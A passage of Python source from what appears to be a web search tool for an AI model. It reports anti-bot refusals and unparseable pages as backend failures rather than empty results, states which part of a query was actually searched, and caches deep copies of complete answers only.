        "not every index was asked." if _search_limit_reached() else "")
    throttled = _throttled_source_note()
    if not hits:
        # "No results" and "the search engine refused to answer" look the
        # same to a caller and mean opposite things. A 202 with no result
        # markup is an anti-bot challenge -- measured on this host, every
        # real query comes back that way -- and reporting it as an empty
        # result set is what pushes a model to answer from memory instead.
        # Say it is a backend failure, and name the alternative, because a
        # working search does exist here under another server.
        # 202 is unambiguous: measured on this host, every real query comes
        # back that way. A 200 needs care -- a query with genuinely nothing
        # to find looks similar, and calling that "blocked" would be a
        # different lie. The engine says so in words when it means it.
        if status == 202:
            reason = (f"the search backend refused this request (HTTP {status}"
                      ": an anti-bot challenge, not an empty result set)")
        elif status and not _said_empty:
            reason = ("the result page could not be parsed: no result markup "
                      "and no 'no results' notice, so whether anything "
                      "matched is unknown")
        else:
            reason = ""
        if reason:
            # A source that stopped answering is news about the search, not
            # about the query: say which one, so "the web had nothing" is not
            # confused with "one of the places that would answer is throttled".
            return {"error": (
                f"{reason}. No results were retrieved and none should be "
                "inferred. The reason does not depend on the wording, so "
                "rephrasing this query and calling again will fail the same "
                "way. If a web search tool from another server is available, use "
                "that; otherwise tell the user the search could not run and "
                f"ask them for a URL.{throttled}{limit_note}"),
                "query": query, "results": [], "result_count": 0,
                "source": "duckduckgo-unavailable", "http_status": status,
                # A source that failed is news even when the answer is an
                # error: which one could not be read is exactly what the
                # caller needs to decide whether anything was checked at all.
                **_ss_accounting(accounting)}

    out = {"query": query, "results": hits, "result_count": len(hits),
           "source": source}
    out.update(_ss_accounting(accounting))
    if public != " ".join(query.split()):
        # The model is told what actually went out whenever that is not the
        # question it wrote: on the base the result said nothing about it, and
        # a caller reading only ``query`` would believe the whole question was
        # searched (the fallback note said so in as many words).
        out["sent_query"] = public
    note = ""
    if narrowed:
        # Why the web search had nothing to give, as it told us: a refusal
        # and an honest "no results" call for different next steps.
        if status == 202:
            why = ("The full web search was not available (the search "
                   "engine refused automated requests)")
        elif _said_empty:
            why = ("The web search found nothing for the text that was sent"
                   if public != " ".join(query.split())
                   else "The web search found nothing for the whole query")
        elif status:
            why = "The web search's result page could not be read"
        else:
            why = "The web search returned no results"
        out["searched_for"] = narrowed
        # The note says exactly what was searched. On the base it claimed the
        # whole query had been, while ``public_query`` had already removed the
        # private shapes from it -- so a model that wrote "the search found
        # nothing about compound DX-4471" had been told something untrue.
        subject = ("the whole query" if public == " ".join(query.split())
                   else f"only the public part of the question ({public!r})")
        note = (f"Nothing matched {subject}; these results are for "
                f"{narrowed!r}. {why}, so these come from "
                + {"openalex": "OpenAlex", "wikipedia": "Wikipedia"}.get(
                    source, "Wikipedia and OpenAlex") + ".")
    note = (note + limit_note).strip()
    if throttled:
        note = (note + throttled).strip()
    if note:
        out["note"] = note
    # Cache what was answered, so a repeated query sends nothing -- but only a
    # WHOLE answer. A search that stopped at its time limit may have missed the
    # source that would have answered it, so caching it would answer a retry
    # five minutes later with less than the retry could have found, and the
    # retry would be told the result was cached.
    #
    # The entry is a SNAPSHOT, not this dict: handing the same object back to
    # the first caller meant a caller that trimmed its result list (a model
    # does) had already edited the cache when the next caller asked, whatever
    # the read side copies. Measured 2026-12-05: emptying ``results`` on the
    # first answer served the second caller one tampered entry.
    if not _search_limit_reached():
        with _CACHE_LOCK:
            _QUERY_CACHE[key] = (time.monotonic() + _QUERY_CACHE_TTL_S,
                                 copy.deepcopy(out))
    return out
